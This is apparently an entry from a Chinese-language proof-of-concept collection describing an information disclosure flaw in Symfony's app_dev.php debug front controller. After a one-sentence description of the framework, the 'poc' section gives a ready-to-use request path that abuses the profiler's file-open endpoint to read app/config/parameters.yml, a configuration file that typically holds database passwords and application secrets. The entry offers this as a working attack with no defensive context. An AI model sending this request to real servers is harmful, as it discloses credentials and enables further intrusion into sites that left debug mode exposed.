## Symfony-app_dev.php信息泄露漏洞

Sensio Labs Symfony是法国Sensio Labs公司的一套免费的、基于MVC架构的PHP开发框架。该框架提供常用的功能组件及工具，可用于快速创建复杂的WEB程序。

## poc

```
/app_dev.php/_profiler/open?file=app/config/parameters.yml
```

![image-20240603090612812](images/jLKmA202406030906924.png)